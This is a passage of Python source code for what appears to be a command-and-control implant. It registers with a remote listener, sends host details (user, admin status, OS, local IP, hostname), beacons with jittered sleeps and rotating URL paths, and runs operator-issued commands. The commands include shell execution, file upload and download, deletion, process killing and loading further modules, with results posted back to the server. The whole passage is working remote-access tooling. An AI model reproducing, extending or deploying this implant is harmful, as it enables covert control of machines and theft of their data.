                    if task_message_json is None:
                        raise ValueError("Multipart response missing 'json' part")
                else:
                    raise ValueError(f"Unexpected content type: {content_type}")

            logging.debug("GET %s", task_message_json)  # DEBUG
            if "command" in task_message_json and "arguments" in task_message_json:
                return TaskLaunchMessage(
                    task_message_json["task_id"],
                    task_message_json["command"],
                    task_message_json["arguments"],
                    task_message_json["data"],
                    payload,
                )

            return TaskInputMessage(
                task_message_json["task_id"],
                task_message_json["data"],
                payload,
            )

    def get_task_message_from_listener(self):
        return self._get_task_message_from_listener()

    def get_task_launch_message_from_listener(self):
        while True:
            task_message = self._get_task_message_from_listener()
            if isinstance(task_message, TaskLaunchMessage):
                return task_message
            logging.warning(  # DEBUG
                f"Ignoring stray {type(task_message).__name__} for task "  # DEBUG
                f"{task_message.task_id} while waiting for a launch message"  # DEBUG
            )  # DEBUG

    def get_task_input_message_from_listener(self, expected_task_id=None):
        while True:
            task_message = self._get_task_message_from_listener()
            if isinstance(task_message, TaskLaunchMessage):
                raise TaskPreemptedError(task_launch_message=task_message)
            if (
                expected_task_id is not None
                and task_message.task_id != expected_task_id
            ):
                logging.warning(  # DEBUG
                    f"Ignoring stray TaskInputMessage for task {task_message.task_id} "  # DEBUG
                    f"while running {expected_task_id}"  # DEBUG
                )  # DEBUG
                continue
            return task_message

    def post_task_message_to_listener(
        self, task_id, success, message="", data=None, payload=None
    ):
        if data is None:
            data = {}
        if self._agent_id is None:
            raise RuntimeError("Agent not registered with listener")

        task_output_message_json = {
            "task_id": task_id,
            "success": success,
            "message": message,
            "data": data,
        }

        if payload is not None:
            # Generate a unique boundary
            boundary = str(uuid.uuid4())

            # Define the Content-Type header
            headers = {
                **EXTRA_HEADERS,
                "Cookie": self._agent_id,
                "Content-Type": f"multipart/form-data; boundary={boundary}",
            }

            # Construct the body as bytes
            body = []

            # JSON Metadata
            body.append(f"--{boundary}".encode())
            body.append(b'Content-Disposition: form-data; name="json"')
            body.append(b"Content-Type: application/json")
            body.append(b"")  # Blank line before data
            body.append(json.dumps(task_output_message_json).encode("utf-8"))

            # Binary Data
            body.append(f"--{boundary}".encode())
            body.append(b'Content-Disposition: form-data; name="payload"')
            body.append(b"Content-Type: application/octet-stream")
            body.append(b"")  # Blank line before data
            body.append(payload)

            # Close the request
            body.append(f"--{boundary}--".encode())
            body.append(b"")

            # Join all parts with CRLF
            data = b"\r\n".join(body)
        else:
            data = json.dumps(task_output_message_json).encode()
            headers = {
                **EXTRA_HEADERS,
                "Cookie": self._agent_id,
                "Content-Type": "application/json",
            }

        with urllib.request.urlopen(
            urllib.request.Request(
                f"{self._listener_base_url}{random.choice(self.results_url_paths)}",
                data=data,
                headers=headers,
                method="POST",
            ),
            timeout=30,
        ):
            pass
        logging.debug(  # DEBUG
            f"POST {task_output_message_json} {len(payload) if payload else 0} "  # DEBUG
            "payload byte(s)"  # DEBUG
        )  # DEBUG


class Agent:
    def __init__(
        self,
        connection,
        module_loader,
    ):
        self.connection = connection
        self.module_loader = module_loader
        self.capability_dispatch = {
            "sleep": sleep_capability,
            "delay": delay_capability,
            "kill": kill_capability,
            "ping": ping_capability,
            "shell": shell_capability,
            "download": download_capability,
            "upload": upload_capability,
            "open": open_capability,
            "cd": cd_capability,
            "ls": ls_capability,
            "pwd": pwd_capability,
            "cat": cat_capability,
            "cp": cp_capability,
            "rm": rm_capability,
            "mv": mv_capability,
            "ps": ps_capability,
            "pkill": pkill_capability,
        }

    def _sleep(self):
        sleep_random(self.connection.sleep_time, self.connection.sleep_time_jitter)

    def run_agent(self):
        def get_is_admin():
            try:
                return os.getuid() == 0
            except AttributeError:
                try:
                    return ctypes.windll.shell32.IsUserAnAdmin() != 0
                except Exception:
                    return False

        def get_local_ip():
            test_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            test_socket.settimeout(0)
            try:
                test_socket.connect(("10.254.254.254", 1))
                local_ip = test_socket.getsockname()[0]
            except Exception:
                local_ip = "127.0.0.1"
            finally:
                test_socket.close()
            return local_ip

        def get_user():
            try:
                return getpass.getuser()
            except Exception:
                return None

        agent_data_querying_functions = {
            "agent_type": lambda: AGENT_TYPE,
            "user": get_user,
            "is_admin": get_is_admin,
            "os": lambda: platform.system() + " " + platform.release(),
            "version": platform.version,
            "arch": platform.machine,
            "pid": os.getpid,
            "locale": lambda: " ".join(str(x) for x in locale.getlocale()),
            "local_ip": get_local_ip,
            "hostname": platform.node,
        }
        agent_data = {}
        for data_name, data_function in agent_data_querying_functions.items():
            try:
                agent_data[data_name] = data_function()
            except Exception as exc:
                logging.error(exc, exc_info=exc)  # DEBUG
                pass

        while True:
            try:
                while True:
                    try:
                        self.connection.register_with_listener(agent_data=agent_data)
                        break
                    except urllib.error.URLError:
                        self._sleep()

                pending_launch = None
                while True:
                    try:
                        if pending_launch is not None:
                            task_launch_message = pending_launch
                            pending_launch = None
                        else:
                            task_launch_message = (
                                self.connection.get_task_launch_message_from_listener()
                            )
                    except urllib.error.HTTPError as exc:
                        if exc.code == 401:
                            break
                        logging.error(exc, exc_info=exc)  # DEBUG
                        self._sleep()
                        continue
                    except urllib.error.URLError as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        self._sleep()
                        continue

                    disconnect = False
                    command = task_launch_message.command
                    capability_context = CapabilityContext(
                        task_launch_message=task_launch_message,
                        connection=self.connection,
                    )

                    try:
                        if command in self.capability_dispatch:
                            self.capability_dispatch[command](capability_context)
                        elif command == "disconnect":
                            disconnect = disconnect_capability(capability_context)
                        else:
                            self.module_loader.run_module(
                                module_name=command,
                                context=capability_context,
                            )
                    except TaskPreemptedError as exc:
                        logging.info(  # DEBUG
                            f"Task {capability_context.task_id} preempted by "  # DEBUG
                            f"incoming launch {exc.task_launch_message.task_id}"  # DEBUG
                        )  # DEBUG
                        pending_launch = exc.task_launch_message
                        continue
                    except urllib.error.HTTPError as exc:
                        if exc.code == 401:
                            break
                        logging.error(exc, exc_info=exc)  # DEBUG
                    except urllib.error.URLError as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        pass
                    except Exception as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        try:
                            self.connection.post_task_message_to_listener(
                                task_id=capability_context.task_id,
                                success=False,
                                message=(
                                    f"Failed to run command '{command}'. "
                                    f"{exc.__class__.__name__}: {exc}"
                                ),
                                data={
                                    "type": exc.__class__.__name__,
                                    "message": str(exc),
                                },
                            )
                        except urllib.error.HTTPError as post_exc:
                            if post_exc.code == 401:
                                break
                            logging.error(post_exc, exc_info=post_exc)  # DEBUG
                        except urllib.error.URLError as post_exc:
                            logging.error(post_exc, exc_info=post_exc)  # DEBUG
                            pass
                    if disconnect:
                        break
                    self._sleep()
            except Exception as exc:
                logging.error(exc, exc_info=exc)  # DEBUG
                self._sleep()


def main():
    logging.basicConfig(level=logging.DEBUG)  # DEBUG
    connection = Connection(
        remote_host=REMOTE_HOST,
        remote_port=REMOTE_PORT,
        sleep_time=SLEEP_TIME,
        sleep_time_jitter=SLEEP_TIME_JITTER,
        tasks_url_paths=TASKS_URL_PATHS,
        results_url_paths=RESULTS_URL_PATHS,
        registration_url_paths=REGISTRATION_URL_PATHS,
    )
    module_loader = ModuleLoader()
    agent = Agent(connection=connection, module_loader=module_loader)
    agent.run_agent()


if __name__ == "__main__":
    main()
